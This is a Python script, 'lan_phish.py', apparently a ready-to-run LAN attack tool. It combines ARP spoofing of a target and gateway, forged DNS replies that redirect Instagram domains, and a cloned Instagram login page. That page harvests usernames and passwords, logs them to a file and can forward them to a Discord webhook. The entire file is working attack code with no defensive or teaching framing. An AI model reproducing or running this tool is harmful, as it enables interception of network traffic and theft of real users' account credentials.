#!/usr/bin/env python3
# lan_phish.py - Windows LAN phishing

import argparse
import os
import sys
import threading
import time
import json
import subprocess
import re
import urllib.request
from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import parse_qs

try:
    from scapy.all import (
        ARP, Ether, IP, UDP, DNS, DNSQR, DNSRR,
        sendp, sniff, get_if_hwaddr, get_if_addr, arping, conf
    )
except ImportError:
    print("[!] scapy not installed. run: pip install scapy")
    sys.exit(1)

PHISH_DOMAINS = [
    "instagram.com", "www.instagram.com",
    "i.instagram.com", "graph.instagram.com",
    "api.instagram.com",
]

WEBHOOK = ""  # put Discord webhook here if you want


class ARPSpoofer(threading.Thread):
    def __init__(self, iface, target_ip, gateway_ip, my_mac):
        super().__init__(daemon=True)
        self.iface = iface
        self.target_ip = target_ip
        self.gateway_ip = gateway_ip
        self.my_mac = my_mac
        self.running = True
        self.target_mac = None
        self.gateway_mac = None

    def _get_mac(self, ip):
        # try scapy arping first
        try:
            ans, _ = arping(ip, iface=self.iface, timeout=3, verbose=False)
            for s, r in ans:
                return r.hwsrc
        except Exception:
            pass
        # fallback: ping then read windows arp cache
        try:
            subprocess.run(
                ["ping", "-n", "1", "-w", "1000", ip],
                capture_output=True, timeout=5
            )
        except Exception:
            pass
        try:
            out = subprocess.run(
                ["arp", "-a", ip],
                capture_output=True, text=True, timeout=5
            ).stdout
            m = re.search(r"([0-9a-fA-F]{2}[-:]){5}[0-9a-fA-F]{2}", out)
            if m:
                mac = m.group(0).replace("-", ":").lower()
                if mac != "ff:ff:ff:ff:ff:ff":
                    return mac
        except Exception:
            pass
        return None

    def run(self):
        self.target_mac = self._get_mac(self.target_ip)
        self.gateway_mac = self._get_mac(self.gateway_ip)

        if not self.target_mac:
            print("[!] target MAC not found: " + self.target_ip)
            return
        if not self.gateway_mac:
            print("[!] gateway MAC not found: " + self.gateway_ip)
            return

        print("[+] Target MAC:  " + self.target_mac)
        print("[+] Gateway MAC: " + self.gateway_mac)
        print("[+] My MAC:      " + self.my_mac)

        poison_target = Ether(dst=self.target_mac) / ARP(
            op=2, psrc=self.gateway_ip, hwsrc=self.my_mac,
            pdst=self.target_ip, hwdst=self.target_mac
        )
        poison_gateway = Ether(dst=self.gateway_mac) / ARP(
            op=2, psrc=self.target_ip, hwsrc=self.my_mac,
            pdst=self.gateway_ip, hwdst=self.gateway_mac
        )

        print("[+] ARP spoofing started")
        while self.running:
            try:
                sendp(poison_target, iface=self.iface, verbose=False)
                sendp(poison_gateway, iface=self.iface, verbose=False)
            except Exception as e:
                print("[!] send error: " + str(e))
            time.sleep(1.5)

    def stop(self):
        self.running = False
        if self.target_mac and self.gateway_mac:
            try:
                fix_target = Ether(dst=self.target_mac) / ARP(
                    op=2, psrc=self.gateway_ip, hwsrc=self.gateway_mac,
                    pdst=self.target_ip, hwdst=self.target_mac
                )
                fix_gateway = Ether(dst=self.gateway_mac) / ARP(
                    op=2, psrc=self.target_ip, hwsrc=self.target_mac,
                    pdst=self.gateway_ip, hwdst=self.gateway_mac
                )
                for _ in range(5):
                    sendp(fix_target, iface=self.iface, verbose=False)
                    sendp(fix_gateway, iface=self.iface, verbose=False)
                    time.sleep(0.5)
            except Exception:
                pass


def make_dns_handler(my_ip):
    def handler(pkt):
        try:
            if pkt.haslayer(DNS) and pkt[DNS].qr == 0 and pkt.haslayer(DNSQR):
                qname = pkt[DNSQR].qname.decode("utf-8", "ignore").rstrip(".").lower()
                for domain in PHISH_DOMAINS:
                    if qname == domain or qname.endswith("." + domain):
                        print("[DNS] " + qname + " -> " + my_ip)
                        spoofed = (
                            IP(dst=pkt[IP].src, src=pkt[IP].dst)
                            / UDP(dport=pkt[UDP].sport, sport=53)
                            / DNS(
                                id=pkt[DNS].id, qr=1, aa=1, rd=1,
                                qd=pkt[DNS].qd,
                                an=DNSRR(rrname=pkt[DNSQR].qname,
                                         ttl=10, rdata=my_ip)
                            )
                        )
                        sendp(Ether(dst=pkt[Ether].src) / spoofed,
                              iface=conf.iface, verbose=False)
                        break
        except Exception:
            pass
    return handler


PHISH_HTML = b"""<!DOCTYPE html>
<html lang="en"><head><meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0">
<title>Instagram</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif;
background:#fafafa;display:flex;align-items:center;justify-content:center;
min-height:100vh;padding:20px}
.card{background:#fff;border:1px solid #dbdbdb;padding:40px 30px 30px;
width:100%;max-width:350px;text-align:center}
.logo{font-family:"Billabong",cursive,serif;font-size:42px;
margin-bottom:30px;color:#262626}
input{width:100%;padding:10px 8px;margin-bottom:6px;
border:1px solid #dbdbdb;border-radius:3px;background:#fafafa;font-size:14px}
button{width:100%;padding:8px;margin-top:8px;background:#0095f6;
color:white;border:none;border-radius:4px;font-weight:600;font-size:14px;cursor:pointer}
.err{color:#ed4956;font-size:14px;margin-top:15px;display:none}
</style></head>
<body><div class="card">
<div class="logo">Instagram</div>
<form id="f">
<input type="text" name="username" placeholder="Phone number, username, or email" required autofocus>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log in</button>
</form>
<div class="err" id="err">Sorry, your password was incorrect. Please double-check your password.</div>
</div>
<script>
document.getElementById('f').addEventListener('submit',async(e)=>{
e.preventDefault();
const fd=new FormData(e.target);
await fetch('/log',{method:'POST',body:new URLSearchParams(fd)});
document.getElementById('err').style.display='block';
document.getElementById('f').reset();
});
</script></body></html>"""


class PhishHandler(BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def do_GET(self):
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(PHISH_HTML)))
        self.end_headers()
        self.wfile.write(PHISH_HTML)

    def do_POST(self):
        if self.path == "/log":
            length = int(self.headers.get("Content-Length", 0))
            body = self.rfile.read(length).decode("utf-8", "ignore")
            p = parse_qs(body)
            username = p.get("username", [""])[0]
            password = p.get("password", [""])[0]
            ip = self.client_address[0]
            ua = self.headers.get("User-Agent", "")
            ts = time.strftime("%Y-%m-%d %H:%M:%S")

            line = "[" + ts + "] " + ip + " user=" + repr(username) + " pass=" + repr(password)
            print("\n" + "=" * 60)
            print(line)
            print("=" * 60 + "\n")

            with open("ig_capture.log", "a", encoding="utf-8") as f:
                f.write(line + "\n")

            if WEBHOOK and "XXXX" not in WEBHOOK:
                try:
                    payload = json.dumps({
                        "content": "**IG**\nUser: `" + username + "`\nPass: `" + password + "`\nIP: `" + ip + "`\nTime: `" + ts + "`"
                    }).encode()
                    req = urllib.request.Request(
                        WEBHOOK, data=payload,
                        headers={"Content-Type": "application/json"})
                    urllib.request.urlopen(req, timeout=5)
                except Exception as e:
                    print("[!] webhook fail: " + str(e))

            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            self.wfile.write(b'{"status":"ok"}')
        else:
            self.send_response(404)
            self.end_headers()


def http_server(port):
    try:
        srv = HTTPServer(("0.0.0.0", port), PhishHandler)
        print("[+] HTTP server on port " + str(port))
        srv.serve_forever()
    except OSError as e:
        print("[!] cannot open port " + str(port) + ": " + str(e))
        print("[!] maybe run as admin, or port in use")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("-i", "--iface", required=True)
    ap.add_argument("-t", "--target", required=True)
    ap.add_argument("-g", "--gateway", required=True)
    ap.add_argument("--http-port", type=int, default=80)
    args = ap.parse_args()

    try:
        my_ip = get_if_addr(args.iface)
        my_mac = get_if_hwaddr(args.iface)
    except Exception as e:
        print("[!] wrong interface: " + str(e))
        sys.exit(1)

    print("[+] Interface: " + args.iface)
    print("[+] My IP:     " + my_ip)
    print("[+] My MAC:    " + my_mac)
    print("[+] Target:    " + args.target)
    print("[+] Gateway:   " + args.gateway)
    print()

    spoofer = ARPSpoofer(args.iface, args.target, args.gateway, my_mac)
    spoofer.start()
    time.sleep(3)

    threading.Thread(target=http_server, args=(args.http_port,), daemon=True).start()

    print("[+] DNS sniffer running... Ctrl+C to stop")
    try:
        sniff(iface=args.iface, filter="udp port 53",
              prn=make_dns_handler(my_ip), store=False)
    except KeyboardInterrupt:
        print("\n[!] stopped. restoring ARP...")
        spoofer.stop()
        time.sleep(3)


if __name__ == "__main__":
    main()